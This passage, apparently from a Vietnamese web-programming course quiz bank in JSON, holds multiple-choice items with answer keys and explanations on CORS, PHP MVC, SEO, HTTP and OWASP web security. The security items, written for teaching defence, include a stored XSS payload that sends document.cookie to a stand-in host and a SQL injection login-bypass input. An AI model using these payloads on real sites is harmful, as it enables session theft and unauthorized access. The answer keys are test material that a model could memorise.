   "why": "Session Fixation xảy ra khi ứng dụng giữ nguyên Session ID cũ trước và sau khi nâng cấp đặc quyền (đăng nhập). Gọi `session_regenerate_id(true)` ngay khi đăng nhập thành công sẽ tạo ID phiên ngẫu nhiên mới và hủy file phiên cũ (`$delete_old_session = true`), vô hiệu hóa ID mà kẻ tấn công nắm giữ.",
   "level": "advanced",
   "lo": "L.O.4.3"
  },
  {
   "section": "7.3 Bài tập nâng cao · CORS Preflight & Credentials",
   "q": "Frontend tại `https://app.example.com` gọi `fetch('https://api.example.com/me', { method: 'PUT', credentials: 'include', headers: { 'Authorization': 'Bearer xxx', 'Content-Type': 'application/json' } })`. Backend trả về `Access-Control-Allow-Origin: *` và `Access-Control-Allow-Credentials: true`. Kết quả trên trình duyệt là gì?",
   "options": [
    "Request thành công vì `*` cho phép mọi domain kể cả khi có `credentials: 'include'`.",
    "Trình duyệt gửi preflight `OPTIONS` trước, nhưng sau đó CHẶN response và báo lỗi CORS vì đặc tả CORS cấm dùng wildcard `*` cho `Access-Control-Allow-Origin` khi `Access-Control-Allow-Credentials: true`; server phải trả về đúng origin cụ thể `https://app.example.com` (kèm `Vary: Origin`).",
    "Trình duyệt bỏ qua preflight `OPTIONS` vì `PUT` là simple request.",
    "Lỗi xảy ra do `Authorization` không được phép dùng trong `fetch()`."
   ],
   "key": [
    1
   ],
   "source": "CO3049 · Bài tập nâng cao · Chương 7",
   "why": "Method `PUT`, header `Authorization` và `Content-Type: application/json` đều kích hoạt CORS preflight (`OPTIONS`). Đồng thời, khi `credentials: 'include'` (`Access-Control-Allow-Credentials: true`), trình duyệt bắt buộc `Access-Control-Allow-Origin` phải là origin cụ thể (ví dụ `https://app.example.com`), tuyệt đối không được dùng `*`.",
   "level": "advanced",
   "lo": "L.O.4.3"
  },
  {
   "section": "8.1 Kiến trúc PHP MVC & URL Rewrite",
   "q": "Trong mẫu kiến trúc **MVC (Model – View – Controller)** của ứng dụng web PHP, vai trò của từng thành phần được phân tách như thế nào?",
   "options": [
    "**Controller** thay thế hoàn toàn máy chủ Apache; **Model** chạy bằng JavaScript trên trình duyệt.",
    "**Model** quản lý dữ liệu và nghiệp vụ (tương tác CSDL); **View** chịu trách nhiệm trình bày giao diện hiển thị cho người dùng; **Controller** tiếp nhận yêu cầu, điều phối Model xử lý và chọn View để trả kết quả.",
    "**View** trực tiếp chạy truy vấn SQL; **Model** định dạng CSS; **Controller** chỉ lưu trữ ảnh tĩnh.",
    "**Model** chỉ dùng cho trang quản trị, còn **View** chỉ dùng cho trang khách."
   ],
   "key": [
    1
   ],
   "source": "PHP-MVC.pdf",
   "why": "Slide `PHP-MVC.pdf` nêu rõ tách biệt mối quan tâm (Separation of Concerns): Model quản lý dữ liệu, View trình bày giao diện, Controller nhận input và điều phối luồng giữa Model và View (qua điểm vào `index.php`).",
   "lo": "L.O.2.3"
  },
  {
   "section": "8.1 Kiến trúc PHP MVC & URL Rewrite",
   "q": "Chức năng chính của tệp `.htaccess` trên máy chủ web Apache là gì?",
   "options": [
    "Ghi nhật ký toàn bộ mật khẩu người dùng đăng nhập vào website.",
    "Lưu trữ hình ảnh, tệp CSS và mã nguồn JavaScript của website.",
    "Cấu hình các thiết lập máy chủ ở cấp thư mục (như điều hướng URL Rewrite với `mod_rewrite`, chuyển hướng 301, kiểm soát truy cập, trang lỗi tùy chỉnh).",
    "Lưu trữ bảng dữ liệu và khóa ngoại của cơ sở dữ liệu MySQL."
   ],
   "key": [
    2
   ],
   "source": "WebPretype_251F_VNese__official.pdf & PHP-MVC.pdf",
   "why": "Trong Apache + PHP MVC, `.htaccess` cấu hình `RewriteEngine On` và `RewriteRule` để biến URL chứa tham số (`index.php?book=123`) thành URL thân thiện (`/books/123`) và chuyển hướng 301.",
   "lo": "L.O.2.3"
  },
  {
   "section": "8.1 Kiến trúc PHP MVC & URL Rewrite",
   "q": "Để tránh bẫy **trùng lặp nội dung (Duplicate Content Trap)** khi cả `/index.php` và `/` cùng hiển thị trang chủ, kỹ thuật chuẩn trong `.htaccess` hoặc PHP Header là gì?",
   "options": [
    "Chặn toàn bộ người dùng truy cập vào `/`.",
    "Dùng mã **HTTP 404 Not Found** cho cả hai đường dẫn.",
    "Chuyển hướng vĩnh viễn bằng mã **HTTP 301 Moved Permanently** (ví dụ `RewriteRule index.(php|html)$ / [R=301,L]`) về một URL chuẩn tắc duy nhất.",
    "Nhân bản thêm một tệp `index2.php` để tăng số lượng trang."
   ],
   "key": [
    2
   ],
   "source": "PHP-MVC.pdf",
   "why": "Slide `PHP-MVC.pdf` (trang 17–18) hướng dẫn dùng HTTP `301 Moved Permanently` (qua `.htaccess` hoặc `header('HTTP/1.1 301 Moved Permanently')`) để hợp nhất sức mạnh SEO về một URL duy nhất.",
   "lo": "L.O.1.3"
  },
  {
   "section": "8.2 Tối ưu hóa công cụ tìm kiếm (SEO)",
   "q": "Tệp `robots.txt` đặt tại thư mục gốc của website có mục đích chính là gì?",
   "options": [
    "Mã hóa toàn bộ cơ sở dữ liệu ngăn hacker tải xuống.",
    "Thiết kế giao diện responsive cho thiết bị di động.",
    "Cung cấp chỉ dẫn cho các trình thu thập dữ liệu (search engine crawlers/bots) biết những đường dẫn nào được phép hoặc không được phép thu thập (crawl).",
    "Tăng tốc độ thực thi mã PHP trên máy chủ."
   ],
   "key": [
    2
   ],
   "source": "WebPretype_251F_VNese__official.pdf & SEO.pdf",
   "why": "`robots.txt` chứa các chỉ thị như `User-agent`, `Disallow`, `Allow`, `Sitemap` nhằm điều hướng bot tìm kiếm. Lưu ý `robots.txt` KHÔNG phải cơ chế bảo mật ẩn dữ liệu nhạy cảm vì bất kỳ ai cũng đọc được nó.",
   "lo": "L.O.1.3"
  },
  {
   "section": "8.2 Tối ưu hóa công cụ tìm kiếm (SEO)",
   "q": "Phân biệt giữa tệp `robots.txt` và tệp `sitemap.xml` trong SEO:",
   "options": [
    "`robots.txt` bắt buộc viết bằng định dạng XML, còn `sitemap.xml` viết bằng văn bản thuần.",
    "`sitemap.xml` dùng để chặn Google lập chỉ mục toàn bộ website.",
    "Hai tệp này có chức năng hoàn toàn giống nhau và không bao giờ dùng đồng thời.",
    "`robots.txt` quy định các vùng bot nên hoặc không nên crawl; còn `sitemap.xml` liệt kê danh sách các URL quan trọng (kèm ngày cập nhật, độ ưu tiên) giúp công cụ tìm kiếm khám phá và lập chỉ mục (index) đầy đủ hơn."
   ],
   "key": [
    3
   ],
   "source": "PHP-MVC.pdf & SEO.pdf",
   "why": "`robots.txt` và `sitemap.xml` bổ trợ cho nhau: `robots.txt` kiểm soát phạm vi crawl (và thường khai báo đường dẫn tới `sitemap.xml`), còn `sitemap.xml` cung cấp bản đồ các URL cần index.",
   "lo": "L.O.1.3"
  },
  {
   "section": "8.2 Tối ưu hóa công cụ tìm kiếm (SEO)",
   "q": "Kỹ thuật nào sau đây **không** thuộc On-Page SEO?",
   "options": [
    "Xây dựng liên kết ngược (Backlinks) chất lượng từ các trang web uy tín bên ngoài trỏ về.",
    "Tối ưu thẻ `<title>`, `<meta name=\"description\">` và cấu trúc thẻ tiêu đề (`<h1>` duy nhất mỗi trang, phân cấp `<h2>`, `<h3>` hợp lý).",
    "Sử dụng URL thân thiện chứa từ khóa và thêm thuộc tính `alt` mô tả chính xác cho hình ảnh (`<img>`).",
    "Tối ưu tốc độ tải trang, thiết kế thân thiện với di động (Mobile-friendly) và sử dụng thẻ ngữ nghĩa HTML5."
   ],
   "key": [
    0
   ],
   "source": "SEO.pdf",
   "why": "Thẻ title/meta/heading, URL thân thiện, thuộc tính `alt`, tốc độ tải trang thuộc **On-Page SEO**. Xây dựng Backlinks từ website khác thuộc **Off-Page SEO**.",
   "lo": "L.O.1.3"
  },
  {
   "section": "8.2 Tối ưu hóa công cụ tìm kiếm (SEO)",
   "q": "Trong SEO, thuật ngữ **SERP** và **Organic Search Results** có nghĩa là gì?",
   "options": [
    "SERP là công cụ nén ảnh tự động của Google.",
    "Organic Search Results là các vị trí quảng cáo phải trả tiền theo lượt nhấp (PPC).",
    "SERP là tên một ngôn ngữ lập trình server-side; Organic Search là tìm kiếm trong cơ sở dữ liệu cục bộ.",
    "SERP là trang kết quả của công cụ tìm kiếm (Search Engine Results Page); Organic Search Results là các kết quả xếp hạng tự nhiên (không phải quảng cáo trả tiền) mà SEO hướng tới cải thiện."
   ],
   "key": [
    3
   ],
   "source": "SEO.pdf",
   "why": "Slide `SEO.pdf` (trang 10–14) phân biệt rõ trên trang SERP có hai loại kết quả: Paid Search (quảng cáo trả phí) và Organic Search (kết quả tự nhiên — mục tiêu chính của SEO).",
   "lo": "L.O.1.3"
  },
  {
   "section": "8.3 Bảo mật Web & OWASP Top 10",
   "q": "Trong lỗ hổng **XSS (Cross-Site Scripting)**, kịch bản tấn công nào xảy ra khi kẻ tấn công chèn mã độc `<script>...</script>` vào ô bình luận, mã này được lưu vào CSDL và tự động thực thi trên trình duyệt của mọi người dùng khác khi họ xem trang?",
   "options": [
    "Buffer Overflow",
    "Stored XSS (Persistent XSS)",
    "Reflected XSS (Non-persistent XSS)",
    "SQL Injection"
   ],
   "key": [
    1
   ],
   "source": "Web Security.pdf",
   "why": "Stored XSS xảy ra khi payload độc hại được lưu bền vững trên server (CSDL/file) và phát tán tới mọi nạn nhân truy cập trang đó. Reflected XSS thì phản xạ ngay qua URL/request.",
   "lo": "L.O.4.3"
  },
  {
   "section": "8.3 Bảo mật Web & OWASP Top 10",
   "q": "Phát biểu nào sau đây là **SAI** về phòng chống XSS khi hiển thị dữ liệu người dùng nhập trong PHP?",
   "options": [
    "Gắn cờ `HttpOnly` cho cookie phiên để giảm thiểu thiệt hại nếu có mã JS độc hại chạy được.",
    "Thiết lập HTTP Response Header **CSP (Content-Security-Policy)** để hạn chế nguồn thực thi script hợp lệ.",
    "Mã hóa ký tự đặc biệt HTML (output encoding) bằng `htmlspecialchars($str, ENT_QUOTES, 'UTF-8')` trước khi `echo` ra trang.",
    "Chỉ cần đổi `method=\"GET\"` thành `method=\"POST\"` là loại bỏ hoàn toàn XSS."
   ],
   "key": [
    3
   ],
   "source": "Web Security.pdf",
   "why": "Đổi GET sang POST không ngăn được XSS (đặc biệt là Stored XSS). Biện pháp cốt lõi là Output Encoding (`htmlspecialchars`), kết hợp lớp phòng thủ chiều sâu CSP và `HttpOnly`.",
   "lo": "L.O.4.3"
  },
  {
   "section": "8.3 Bảo mật Web & OWASP Top 10",
   "q": "Lỗ hổng **CSRF (Cross-Site Request Forgery)** khai thác cơ chế nào của trình duyệt và cách phòng chống tiêu chuẩn là gì?",
   "options": [
    "Khai thác lỗi tràn bộ đệm trong trình dịch C của Apache; phòng chống bằng cách tăng RAM máy chủ.",
    "Khai thác việc đặt tên biến CSS trùng nhau; phòng chống bằng cách dùng Flexbox.",
    "Khai thác việc chưa cài đặt jQuery; phòng chống bằng cách nhúng Bootstrap.",
    "Khai thác việc trình duyệt tự động đính kèm Cookie phiên của nạn nhân khi gửi request từ một trang web độc hại sang trang đích; phòng chống bằng **Anti-CSRF Token** ngẫu nhiên theo phiên và thuộc tính cookie `SameSite`."
   ],
   "key": [
    3
   ],
   "source": "Web Security.pdf",
   "why": "CSRF lợi dụng niềm tin của server đối với cookie do trình duyệt nạn nhân tự động gửi kèm. Anti-CSRF token (mà trang ngoài không đọc được do SOP) và `SameSite=Lax/Strict` giúp ngăn chặn triệt để.",
   "lo": "L.O.4.3"
  },
  {
   "section": "8.3 Bảo mật Web & OWASP Top 10",
   "q": "Trong danh sách OWASP Top 10 (theo bài giảng `Web Security.pdf`), một hệ thống cho phép người dùng thường chỉ cần sửa tham số URL từ `/profile?user_id=102` thành `/profile?user_id=101` để xem hoặc chỉnh sửa thông tin cá nhân của người khác là ví dụ điển hình của lỗ hổng nào?",
   "options": [
    "Broken Access Control (Kiểm soát truy cập bị hỏng / IDOR)",
    "Unoptimized SEO",
    "DNS Spoofing",
    "Cross-Site Scripting (XSS)"
   ],
   "key": [
    0
   ],
   "source": "Web Security.pdf",
   "why": "Khi server không kiểm tra quyền sở hữu/phân quyền (authorization) đối với đối tượng được truy cập qua ID (Insecure Direct Object Reference – IDOR), đó là lỗ hổng Broken Access Control.",
   "lo": "L.O.4.3"
  },
  {
   "section": "8.3 Bảo mật Web & OWASP Top 10",
   "q": "Cách lưu trữ mật khẩu người dùng vào cơ sở dữ liệu nào sau đây là **an toàn và đạt chuẩn** trong PHP hiện đại?",
   "options": [
    "Dùng hàm băm mật khẩu chuyên dụng có muối ngẫu nhiên (salted slow hash) như `password_hash($pwd, PASSWORD_DEFAULT)` (bcrypt/Argon2) và xác thực bằng `password_verify()`.",
    "Mã hóa bằng Base64 (`base64_encode($pwd)`) rồi lưu vào CSDL.",
    "Chỉ băm bằng `md5($pwd)` hoặc `sha1($pwd)` không có salt vì nhanh và gọn.",
    "Lưu trực tiếp mật khẩu dạng văn bản rõ (plaintext) để dễ gửi lại cho người dùng khi quên mật khẩu."
   ],
   "key": [
    0
   ],
   "source": "Web Security.pdf",
   "why": "Base64 chỉ là mã hóa biểu diễn (giải mã được ngay), MD5/SHA1 không salt quá nhanh và dễ bị bẻ bằng Rainbow Table/GPU. `password_hash()` dùng thuật toán chậm có salt ngẫu nhiên (bcrypt/Argon2) là chuẩn bảo mật hiện nay.",
   "lo": "L.O.4.3"
  },
  {
   "section": "8.3 Bảo mật Web & OWASP Top 10",
   "q": "Thực hành nào sau đây là **SAI** khi triển khai hệ thống thực tế (production)?",
   "options": [
    "Không hiển thị thông báo lỗi chi tiết (stack trace, cấu trúc bảng SQL) trực tiếp ra màn hình người dùng cuối; chỉ ghi vào tệp log nội bộ.",
    "Giữ nguyên tài khoản quản trị mặc định `admin/admin` và bật `display_errors = On` trên môi trường production để tiện sửa lỗi.",
    "Áp dụng nguyên tắc \"Không bao giờ tin tưởng dữ liệu đầu vào\" (Don't trust input) và nguyên tắc đặc quyền tối thiểu (Least Privilege) cho tài khoản CSDL.",
    "Tắt các dịch vụ, cổng mạng không cần thiết và cập nhật bản vá bảo mật thường xuyên."
   ],
   "key": [
    1
   ],
   "source": "Web Security.pdf",
   "why": "Bật `display_errors = On` và để mật khẩu mặc định là các lỗ hổng nghiêm trọng (Error Handling & Server Misconfiguration) giúp kẻ tấn công thu thập thông tin hệ thống và chiếm quyền quản trị.",
   "lo": "L.O.4.3"
  },
  {
   "section": "8.1 Bài tập nâng cao · SQL Injection Bypass Analysis",
   "q": "Xét đoạn mã đăng nhập PHP bị lỗi:\n```php\n$sql = \"SELECT id, role FROM users WHERE username = '\" . $_POST['user'] . \"' AND password = '\" . $_POST['pass'] . \"'\";\n```\nNếu kẻ tấn công nhập `username` là `admin' -- ` (có dấu cách sau `--`) và `password` bất kỳ, câu SQL thực thi sẽ trở thành gì và hậu quả ra sao?",
   "options": [
    "Lỗi cú pháp SQL vì có dấu nháy đơn thừa sau `admin`.",
    "`SELECT id, role FROM users WHERE username = 'admin' -- ' AND password = '...'` — phần kiểm tra mật khẩu bị biến thành chú thích (comment) trong MySQL, cho phép đăng nhập tài khoản `admin` mà không cần biết mật khẩu.",
    "MySQL tự động thoát (escape) ký tự `--` nên truy vấn không trả về dòng nào.",
    "Chỉ đăng nhập được nếu mật khẩu trong CSDL cũng chứa `--`."
   ],
   "key": [
    1
   ],
   "source": "CO3049 · Bài tập nâng cao · Chương 8",
   "why": "Trong MySQL, `-- ` (hai dấu gạch ngang theo sau bởi khoảng trắng) bắt đầu chú thích đến hết dòng. Dấu `'` đóng chuỗi `username`, phần `AND password = '...'` bị bỏ qua hoàn toàn, dẫn đến bypass xác thực. Phòng chống bằng Prepared Statements.",
   "level": "advanced",
   "lo": "L.O.4.3"
  },
  {
   "section": "8.2 Bài tập nâng cao · Stored XSS & Output Encoding",
   "q": "Một diễn đàn lưu trực tiếp nội dung bài viết vào MySQL và hiển thị bằng `echo $row['content'];`. Kẻ tấn công đăng bài chứa `<img src=x onerror=fetch('https://evil.test/?c='+document.cookie)>`. Khi mọi người dùng khác mở xem bài viết, mã độc tự chạy. Đây là loại XSS nào và cách phòng chống chuẩn nhất ở tầng hiển thị HTML là gì?",
   "options": [
    "Reflected XSS; chỉ cần lọc bỏ chuỗi `alert` bằng regex là đủ.",
    "Stored (Persistent) XSS; cần mã hóa đầu ra theo ngữ cảnh bằng `htmlspecialchars($row['content'], ENT_QUOTES | ENT_SUBSTITUTE, 'UTF-8')` kết hợp Content Security Policy (CSP) và cờ `HttpOnly` cho cookie.",
    "DOM-based XSS; chỉ cần chuyển từ HTTP sang HTTPS là ngăn chặn hoàn toàn.",
    "Stored XSS; chỉ cần dùng Prepared Statements khi `INSERT` vào MySQL là mã HTML sẽ tự động bị vô hiệu hóa khi render."
   ],
   "key": [
    1
   ],
   "source": "CO3049 · Bài tập nâng cao · Chương 8",
   "why": "Mã độc được lưu bền vững trong CSDL và thực thi với mọi nạn nhân xem trang nên là Stored XSS. Prepared Statements chỉ chống SQLi chứ KHÔNG chống XSS; HTTPS chỉ mã hóa đường truyền. Cần context-aware output encoding (`htmlspecialchars` với `ENT_QUOTES` và UTF-8) cộng thêm CSP và `HttpOnly`.",
   "level": "advanced",
   "lo": "L.O.4.3"
  },
  {
   "section": "8.3 Bài tập nâng cao · CSRF Attack Flow & Defense",
   "q": "Người dùng đang đăng nhập ở `bank.example.com` (xác thực bằng Session Cookie). Sau đó họ truy cập trang độc hại `promo.evil.com` chứa form ẩn tự động gửi `POST https://bank.example.com/transfer` chuyển tiền sang tài khoản kẻ tấn công. Vì sao cuộc tấn công CSRF thành công và cơ chế Anti-CSRF Token ngăn chặn bằng cách nào?",
   "options": [
    "Do kẻ tấn công đọc được Session Cookie của `bank.example.com` qua `document.cookie`; Anti-CSRF Token mã hóa lại mật khẩu người dùng.",
    "Do trình duyệt tự động đính kèm cookie của `bank.example.com` vào request cross-site. Anti-CSRF Token sinh chuỗi ngẫu nhiên bí mật gắn với phiên và nhúng trong form; do Same-Origin Policy, `promo.evil.com` không thể đọc được token này để gửi kèm nên server từ chối request.",
    "Do `bank.example.com` không dùng HTTPS; bật HTTPS sẽ chặn hoàn toàn CSRF.",
    "Do dùng phương thức `POST` thay vì `GET`; chuyển sang `GET` sẽ chống được CSRF."
   ],
   "key": [
    1
   ],
   "source": "CO3049 · Bài tập nâng cao · Chương 8",
   "why": "CSRF lợi dụng việc trình duyệt tự gửi cookie theo domain đích (khi không có `SameSite=Strict/Lax`). Kẻ tấn công không cần đọc cookie mà chỉ cần gửi request mù. Anti-CSRF Synchronizer Token hoạt động vì Same-Origin Policy ngăn trang độc hại đọc HTML/token của `bank.example.com`, khiến request giả mạo thiếu hoặc sai token.",
   "level": "advanced",
   "lo": "L.O.4.3"
  },
  {
   "section": "8.4 Bài tập nâng cao · Password Hashing, MVC & Technical SEO",
   "q": "Trong một dự án web theo kiến trúc MVC, cách làm nào sau đây là **SAI** về bảo mật mật khẩu, tách trách nhiệm và SEO?",
   "options": [
    "Lưu mật khẩu bằng `password_hash($pwd, PASSWORD_DEFAULT)` (bcrypt/Argon2id có salt ngẫu nhiên và cost factor) và kiểm tra bằng `password_verify()`, KHÔNG dùng `md5($pwd)` hay `sha1($pwd)` vì quá nhanh và dễ bị brute-force/rainbow table.",
    "Trong MVC, Controller điều phối request/response, Model đảm nhiệm logic nghiệp vụ và truy cập dữ liệu, còn View chỉ phụ trách trình bày giao diện (không viết truy vấn SQL trực tiếp trong View).",
    "Dùng `<link rel=\"canonical\" href=\"...\">` để gộp tín hiệu SEO cho các URL trùng lặp nội dung (như tham số sắp xếp `?sort=price`), và dùng thẻ `<meta name=\"robots\" content=\"noindex\">` (thay vì chỉ chặn trong `robots.txt`) khi muốn chắc chắn một trang không xuất hiện trên kết quả tìm kiếm.",
    "Viết toàn bộ truy vấn `mysqli_query()` bên trong file View `.php` và dùng `md5($pwd)` giúp tối ưu hóa Core Web Vitals (LCP và CLS)."
   ],
   "key": [
    3
   ],
   "source": "CO3049 · Bài tập nâng cao · Chương 8",
   "why": "`password_hash()` dùng thuật toán chậm có salt riêng (bcrypt/Argon2) chống brute-force hiệu quả hơn hẳn MD5/SHA1. MVC tách rõ Model–View–Controller giúp dễ bảo trì và kiểm thử. Về SEO, `canonical` xử lý duplicate URL, còn `robots.txt` chỉ chặn crawl chứ URL vẫn có thể bị index từ backlink nên cần `noindex`. Đưa SQL vào View phá vỡ MVC và không liên quan đến LCP/CLS.",
   "level": "advanced",
   "lo": "L.O.4.3"
  },
  {
   "section": "1.1 Kiến trúc Internet, Web & HTTP",
   "q": "Trong mô hình client–server của Web, trình tự nào đúng?",
   "options": [
    "Client gửi request → server xử lý hoặc tìm dữ liệu → server gửi response → client hiển thị",
    "Server gửi request → client xử lý → client gửi response → server hiển thị",
    "Client gửi response → server gửi request → client hiển thị",
    "Server tự đẩy trang tới client mà không cần request"
   ],
   "key": [
    0
   ],
   "source": "Chương 0, slide 12",
   "why": "Client (trình duyệt) **luôn chủ động** gửi request. Server **chờ** request rồi mới trả response.\n**Tránh nhầm:** request đi từ client, response đi từ server.",
   "lo": "L.O.1.1"
  },
  {
   "section": "1.1 Kiến trúc Internet, Web & HTTP",
   "q": "Trong URL `http://www.cse.hcmut.edu.vn/site/vi/Category`, phần `/site/vi/Category` gọi là gì?",
   "options": [
    "Pathname, cho server biết tìm tài nguyên ở đâu",
    "Scheme, cho biết giao thức sử dụng",
    "Server domain name, xác định máy chủ",
    "Query string, chứa tham số"
   ],
   "key": [
    0
   ],
   "source": "Chương 0, slide 13",
   "why": "Cấu trúc: `<scheme>://<server-domain-name>/<pathname>`.\n• `http`: scheme\n• `www.cse.hcmut.edu.vn`: tên miền\n• `/site/vi/Category`: pathname",
   "lo": "L.O.1.1"
  },
  {
   "section": "1.1 Kiến trúc Internet, Web & HTTP",
   "q": "Khi bấm một liên kết, việc nào xảy ra **đầu tiên** sau khi trình duyệt tách được tên miền?",
   "options": [
    "Hỏi DNS để lấy địa chỉ IP",
    "Mở kết nối TCP tới cổng 80",
    "Gửi yêu cầu trang web",
    "Hiển thị tài liệu"
   ],
   "key": [
    0
   ],
   "source": "Chương 0, slide 15",
   "why": "Thứ tự theo slide:\n1. Tách tên miền từ URL.\n2. Hỏi **DNS** để lấy IP.\n3. Mở kết nối **TCP** (cổng 80).\n4. Gửi request.\n5. Server gửi tệp rồi đóng kết nối.\n6. Client hiển thị.\nPhải có IP thì mới mở được kết nối.",
   "lo": "L.O.1.1"
  },
  {
   "section": "1.1 Kiến trúc Internet, Web & HTTP",
   "q": "Nhóm nào gồm toàn **web server**?",
   "options": [
    "Apache, IIS, Nginx",
    "Chrome, Firefox, Safari",
    "MySQL, Oracle, PostgreSQL",
    "Apache, Chrome, MySQL"
   ],
   "key": [
    0
   ],
   "source": "Chương 0, slide 14",
   "why": "Web server chờ request và trả tài liệu. Chrome, Firefox, Safari là trình duyệt (client). MySQL, Oracle, PostgreSQL là hệ quản trị CSDL.",
   "lo": "L.O.1.1"
  },
  {
   "section": "1.1 Kiến trúc Internet, Web & HTTP",
   "q": "Ai đề xuất World Wide Web tại CERN năm 1989?",
   "options": [
    "Tim Berners-Lee",
    "Brendan Eich",
    "Rasmus Lerdorf",
    "John Resig"
   ],
   "key": [
    0
   ],
   "source": "Chương 0, slide 8",
   "why": "• Tim Berners-Lee: World Wide Web.\n• Brendan Eich: JavaScript (1995).\n• Rasmus Lerdorf: PHP.\n• John Resig: jQuery (2006).",
   "lo": "L.O.1.1"
  },
  {
   "section": "1.1 Kiến trúc Internet, Web & HTTP",
   "q": "Vì sao Web cần cookie?",
   "options": [
    "Vì HTTP không nhớ gì giữa các request, nên cần một dấu hiệu để nhận ra cùng một người dùng",
    "Vì HTTP không truyền được hình ảnh",
    "Vì trình duyệt không lưu được mật khẩu",
    "Vì TCP không có địa chỉ IP"
   ],
   "key": [
    0
   ],
   "source": "Chương 0, slide 16–17",
   "why": "HTTP là **stateless**: mỗi request độc lập. Cookie được trình duyệt gửi kèm mỗi lần nên server nhận ra \"vẫn là người đó\".",
   "lo": "L.O.1.1"
  },
  {
   "section": "1.1 Kiến trúc Internet, Web & HTTP",
   "q": "HTTP/1.1 khác HTTP/1.0 ở điểm nào theo bài giảng?",
   "options": [
    "HTTP/1.1 tự nhớ người dùng nên không cần cookie",
    "HTTP/1.1 dùng UDP thay cho TCP",
    "HTTP/1.1 bỏ phương thức GET",
    "Kết nối TCP được giữ lại (persistent) để dùng cho nhiều request"
   ],
   "key": [
    3
   ],
   "source": "Chương 0, slide 16",
   "why": "Persistent chỉ nói về **kết nối**, giúp đỡ phải bắt tay TCP lại. Giao thức vẫn **stateless**: server vẫn không biết hai request có cùng một người dùng.",
   "lo": "L.O.1.1"
  },
  {
   "section": "1.1 Kiến trúc Internet, Web & HTTP",
   "q": "Web tĩnh và web động khác nhau thế nào?",
   "options": [
    "Web tĩnh trả về tệp có sẵn; web động do server sinh nội dung, thường lấy từ CSDL",
    "Web tĩnh không có hình ảnh; web động có hình ảnh",
    "Web tĩnh dùng HTTP; web động dùng FTP",
    "Web tĩnh chạy trên server; web động chạy không cần server"
   ],
   "key": [
    0
   ],
   "source": "Chương 0, slide 10",
   "why": "Tệp `.html` gửi nguyên trạng là tĩnh. Tệp `.php` chạy trên server, mỗi người có thể nhận HTML khác nhau, là động.",
   "lo": "L.O.1.1"
  },
  {
   "section": "1.1 Kiến trúc Internet, Web & HTTP",
   "q": "Người dùng đã đăng nhập nhưng không có quyền xem trang quản trị. Mã trạng thái nào phù hợp nhất?",
   "options": [
    "403 Forbidden",
    "401 Unauthorized",
    "404 Not Found",
    "500 Internal Server Error"
   ],
   "key": [
    0
   ],
   "source": "Chương 8 – Web Services",
   "why": "• **401**: chưa xác thực, \"bạn là ai?\"\n• **403**: đã biết bạn là ai, nhưng **không có quyền**\n• **404**: không tìm thấy\n• **500**: lỗi phía server",
   "lo": "L.O.1.1"
  },
  {
   "section": "1.1 Kiến trúc Internet, Web & HTTP",
   "q": "API vừa tạo thành công một sản phẩm mới. Mã trạng thái phù hợp nhất là gì?",
   "options": [
    "204 No Content",
    "301 Moved Permanently",
    "400 Bad Request",
    "201 Created"
   ],
   "key": [
    3
   ],
   "source": "Chương 8 – Web Services",
   "why": "• **200**: thành công nói chung\n• **201**: đã tạo tài nguyên mới (sau POST)\n• **204**: thành công nhưng không có nội dung trả về (hay dùng sau DELETE)",
   "lo": "L.O.1.1"
  },
  {
   "section": "1.1 Kiến trúc Internet, Web & HTTP",
   "q": "Phương thức HTTP `HEAD` dùng để làm gì?",
   "options": [
    "Lấy phần header của phản hồi, không lấy nội dung",
    "Gửi tệp lên đầu danh sách trên server",
    "Lấy nội dung trong thẻ `<head>` của trang HTML",
    "Xóa header của trang"
   ],
   "key": [
    0
   ],
   "source": "Chương 8 – Web Services",
   "why": "HEAD giống GET nhưng không có body. Dùng để kiểm tra tệp có tồn tại không, dung lượng bao nhiêu, sửa lần cuối khi nào. Nó không liên quan tới thẻ `<head>`.",
   "lo": "L.O.1.1"
  },
  {
   "section": "1.2 Cấu trúc HTML5 & Semantic DOM",
   "q": "Khai báo nào đặt ở dòng đầu tiên của tài liệu HTML5?",
   "options": [
    "`<!DOCTYPE html PUBLIC \"-//W3C//DTD HTML 4.0 Transitional//EN\">`",
    "`<html version=\"5\">`",
    "`<?xml version=\"1.0\"?>`",
    "`<!DOCTYPE html>`"
   ],
   "key": [
    3
   ],
   "source": "Chương 1; ghi chú buổi 2",
   "why": "HTML5 rút gọn còn `<!DOCTYPE html>`. Phương án thứ hai là của HTML 4.0. Thiếu DOCTYPE thì trình duyệt chạy ở chế độ quirks, bố cục có thể sai.",
   "lo": "L.O.1.2"
  },
  {
   "section": "1.2 Cấu trúc HTML5 & Semantic DOM",
   "q": "Ba phần tử bắt buộc trong khung một tài liệu HTML là gì?",
   "options": [
    "`<head>`, `<header>`, `<footer>`",
    "`<html>`, `<title>`, `<div>`",
    "`<header>`, `<main>`, `<footer>`",
    "`<html>`, `<head>`, `<body>`"
   ],
   "key": [
    3
   ],
   "source": "Chương 1, slide 5",
   "why": "Khung nên viết được không cần nhìn:\n```html\n<!DOCTYPE html>\n<html lang=\"vi\">\n<head>\n  <meta charset=\"UTF-8\">\n  <title>Tiêu đề</title>\n</head>\n<body>\n</body>\n</html>\n```\n**Tránh nhầm:** `<head>` (thông tin trang) khác `<header>` (phần đầu nhìn thấy được).",
   "lo": "L.O.1.2"
  },
  {
   "section": "1.2 Cấu trúc HTML5 & Semantic DOM",
   "q": "Đoạn nào lồng thẻ **đúng**?",
   "options": [
    "`<h1>Xem <a href=\"#\">tại đây</a></h1>`",
    "`<h1>Xem <a href=\"#\">tại đây</h1></a>`",
    "`<p>Đoạn 1 <h2>Tiêu đề</p></h2>`",
    "`<b><i>Chữ</b></i>`"
   ],
   "key": [
    0
   ],
   "source": "Chương 1, slide 12",
   "why": "Quy tắc: **mở sau thì đóng trước**. Các phần tử không được chồng chéo lên nhau.",
   "lo": "L.O.1.2"
  },
  {
   "section": "1.2 Cấu trúc HTML5 & Semantic DOM",
   "q": "Thuộc tính (attribute) của một phần tử HTML được viết ở đâu?",
   "options": [
    "Trong thẻ mở",
    "Trong thẻ đóng",
    "Giữa thẻ mở và thẻ đóng",
    "Trong thẻ `<head>`"
   ],
   "key": [
    0
   ],
   "source": "Chương 1, slide 7",
   "why": "Dạng `tên=\"giá trị\"`, ví dụ `<a href=\"index.html\">`. Thẻ đóng không bao giờ có thuộc tính.",
   "lo": "L.O.1.2"
  },
  {
   "section": "1.2 Cấu trúc HTML5 & Semantic DOM",
   "q": "Thẻ nào nhấn mạnh **ý nghĩa quan trọng** của chữ, thường hiện đậm?",
   "options": [
    "`<em>`",
    "`<i>`",
